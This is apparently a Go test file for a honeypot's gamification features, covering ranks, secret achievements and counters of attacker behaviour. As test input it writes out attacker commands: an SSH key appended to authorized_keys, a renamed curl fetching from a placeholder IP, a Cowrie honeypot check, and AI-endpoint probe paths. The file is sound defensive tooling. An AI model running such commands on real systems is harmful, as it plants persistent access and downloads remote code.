package main

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"
	"time"
)

func TestRanksUpTo30(t *testing.T) {
	for lv, want := range map[int]string{19: "Black Ice", 20: "Daemon Warden", 25: "Neural Sentinel", 30: "Zero-Day Oracle"} {
		if got := rankOf(lv); got != want {
			t.Errorf("rankOf(%d) = %q, want %q", lv, got, want)
		}
	}
}

// From level 11 to 30 every level unlocks exactly one cosmetic.
func TestOneUnlockPerLevel(t *testing.T) {
	ids := map[string]bool{}
	per := map[int]int{}
	for _, u := range unlocks {
		if ids[u.ID] {
			t.Errorf("duplicate unlock %s", u.ID)
		}
		ids[u.ID] = true
		per[u.Lv]++
		if u.Kind == "theme" && u.Color == "" {
			t.Errorf("theme %s without a color", u.ID)
		}
		if kindLabel[u.Kind] == "" {
			t.Errorf("unlock %s has unknown kind %q", u.ID, u.Kind)
		}
	}
	for lv := 11; lv <= 30; lv++ {
		if per[lv] != 1 {
			t.Errorf("level %d has %d unlocks", lv, per[lv])
		}
	}
}

func TestAchievementsUnique(t *testing.T) {
	if len(achievements) != 56 {
		t.Fatalf("%d achievements, want 56", len(achievements))
	}
	ids := map[string]achDef{}
	for _, a := range achievements {
		if _, dup := ids[a.ID]; dup {
			t.Errorf("duplicate achievement %s", a.ID)
		}
		ids[a.ID] = a
	}
	for _, id := range []string{"ghost_shell", "eternal_sleep", "bestiary_master", "sisyphus"} {
		if !ids[id].Secret {
			t.Errorf("%s should be secret", id)
		}
	}
}

func achView(b *brain, id string) map[string]any {
	for _, a := range b.gameView()["achievements"].([]map[string]any) {
		if a["id"] == id {
			return a
		}
	}
	return nil
}

// A locked secret gives nothing away: no name, no description, no progress.
func TestSecretHiddenInView(t *testing.T) {
	b := testBrain(t)
	a := achView(b, "ghost_shell")
	if a == nil || a["name"] != "???" || a["desc"] != "???" || a["secret"] != true {
		t.Fatalf("locked secret: %v", a)
	}
	if _, ok := a["progress"]; ok {
		t.Fatalf("locked secret shows progress: %v", a)
	}
	if _, ok := a["target"]; ok {
		t.Fatalf("locked secret shows its target: %v", a)
	}
	b.game().MaxCmdsIP = 100
	b.checkAchievements()
	if a := achView(b, "ghost_shell"); a["name"] != "Ghost in the shell" || a["unlocked"] != true {
		t.Fatalf("unlocked secret: %v", a)
	}
}

// The state saved by the release before this one loads and keeps working.
func TestOldStateLoads(t *testing.T) {
	var g Game
	if err := json.Unmarshal([]byte(`{"xp":10098,"unlocked":{"explorer":"2026-12-01"}}`), &g); err != nil {
		t.Fatal(err)
	}
	b := testBrain(t)
	b.S.Game = &g
	b.checkAchievements()
	b.gameView()
	if levelOf(b.game().XP) != 10 || b.game().Unlocked["explorer"] != "2026-12-01" {
		t.Fatalf("state changed: xp %d unlocked %v", b.game().XP, b.game().Unlocked)
	}
}

func TestNewTiersFire(t *testing.T) {
	b := testBrain(t)
	g := b.game()
	g.Bans = 5000
	for i := 0; i < 60; i++ {
		g.Seen[fmt.Sprintf("C%02d", i)] = true
	}
	g.MaxTrap = (72 * time.Hour).Seconds()
	b.checkAchievements()
	for _, id := range []string{"glacier", "cartographer", "eternal_sleep"} {
		if g.Unlocked[id] == "" {
			t.Errorf("%s not unlocked", id)
		}
	}
	if g.Unlocked["permafrost"] != "" || g.Unlocked["atlas"] != "" {
		t.Errorf("next tier unlocked too early: %v", g.Unlocked)
	}
}

// A bot that looks for a honeypot and then keeps typing counts once.
func TestHoneypotCountersFromShell(t *testing.T) {
	b := testBrain(t)
	g := b.game()
	ip := "198.51.100.4"
	b.bestCommand(ip, "ls /opt/cowrie", false)
	if g.HPChecks != 1 || g.SeenThrough != 0 {
		t.Fatalf("after the check: %d checks, %d seen through", g.HPChecks, g.SeenThrough)
	}
	for i := 0; i < 5; i++ {
		b.bestCommand(ip, fmt.Sprintf("uname -a #%d", i), false)
	}
	if g.SeenThrough != 1 {
		t.Fatalf("after 5 more commands: %d", g.SeenThrough)
	}
	for i := 0; i < 10; i++ {
		b.bestCommand(ip, fmt.Sprintf("id #%d", i), false)
	}
	b.bestCommand(ip, "ls /home/richard", false)
	for i := 0; i < 6; i++ {
		b.bestCommand(ip, fmt.Sprintf("w #%d", i), false)
	}
	if g.HPChecks != 2 || g.SeenThrough != 1 {
		t.Fatalf("same bot again: %d checks, %d seen through", g.HPChecks, g.SeenThrough)
	}
}

func TestMaxCmdsPerIP(t *testing.T) {
	b := testBrain(t)
	for i := 0; i < 3; i++ {
		b.bestCommand("198.51.100.4", "id", false)
	}
	for i := 0; i < 7; i++ {
		b.bestCommand("198.51.100.5", "id", false)
	}
	if got := b.game().MaxCmdsIP; got != 7 {
		t.Fatalf("MaxCmdsIP = %d", got)
	}
}

func TestKeysAndAliasesCount(t *testing.T) {
	b := testBrain(t)
	b.keysIn("198.51.100.4", "echo "+testKeyED+" x@y >> ~/.ssh/authorized_keys")
	b.keysIn("198.51.100.4", "cp /usr/bin/curl /tmp/cd1; /tmp/cd1 http://203.0.113.9/x")
	if g := b.game(); g.Keys != 1 || g.Aliases != 1 {
		t.Fatalf("keys %d, aliases %d", g.Keys, g.Aliases)
	}
}

func TestAIProbesCount(t *testing.T) {
	b := testBrain(t)
	b.onLure(lureEv("198.51.100.4", "miss", "path", "/v1/models"))
	b.onLure(lureEv("198.51.100.4", "miss", "path", "/mcp/"))
	b.onLure(lureEv("198.51.100.4", "miss", "path", "/wp-login.php")) // not AI
	if got := b.game().AIProbes; got != 2 {
		t.Fatalf("AIProbes = %d", got)
	}
}

// The GeoIP/registry comparison runs at most every 10 minutes.
func TestGapIPsThrottled(t *testing.T) {
	b := testBrain(t)
	netAt(b, "102.0.0.0", "102.0.0.255", "SC")
	for _, ip := range []string{"102.0.0.1", "102.0.0.2", "102.0.0.3"} {
		b.profile(ip)
	}
	b.geo["102.0.0.1"] = Geo{CC: "FR", Name: "France"}
	b.geo["102.0.0.2"] = Geo{CC: "FR", Name: "France"}
	b.checkAchievements()
	g := b.game()
	if g.gapIPs != 2 {
		t.Fatalf("gapIPs = %d", g.gapIPs)
	}
	b.geo["102.0.0.3"] = Geo{CC: "DE", Name: "Germany"}
	b.checkAchievements()
	if g.gapIPs != 2 {
		t.Fatalf("recounted too soon: %d", g.gapIPs)
	}
	g.gapAt = g.gapAt.Add(-11 * time.Minute)
	b.checkAchievements()
	if g.gapIPs != 3 {
		t.Fatalf("after 11 minutes: %d", g.gapIPs)
	}
}

// Only attackers with a profile are compared: b.geo keeps every IP ever seen
// and is never pruned, and the comparison runs with the brain locked.
func TestGapIPsOnlyProfiled(t *testing.T) {
	b := testBrain(t)
	netAt(b, "102.0.0.0", "102.0.0.255", "SC")
	b.profile("102.0.0.1")
	b.geo["102.0.0.1"] = Geo{CC: "FR", Name: "France"}
	b.geo["102.0.0.2"] = Geo{CC: "FR", Name: "France"} // seen once, no profile
	b.checkAchievements()
	if got := b.game().gapIPs; got != 1 {
		t.Fatalf("gapIPs = %d, want 1", got)
	}
}

// A dump through the fake Elasticsearch shows in the feed once at the start,
// then at every 10,000 records, not at every scroll page.
func TestESDumpFeed(t *testing.T) {
	b := testBrain(t)
	ip := "198.51.100.9"
	b.onLure(lureEv(ip, "es", "dump", "customers 500"))
	for i := 0; i < 25; i++ {
		b.onLure(lureEv(ip, "es", "dump", "customers 500 scroll"))
	}
	p := b.profile(ip)
	if p.Dumped != 13000 {
		t.Fatalf("Dumped = %d", p.Dumped)
	}
	var msgs []string
	for _, e := range b.S.Feed {
		if strings.Contains(e.Msg, "records") {
			msgs = append(msgs, e.Msg)
		}
	}
	// the feed is newest first
	if len(msgs) != 2 || !strings.Contains(msgs[1], "500 fake records") || !strings.Contains(msgs[0], "10,000") {
		t.Fatalf("feed: %q", msgs)
	}
}
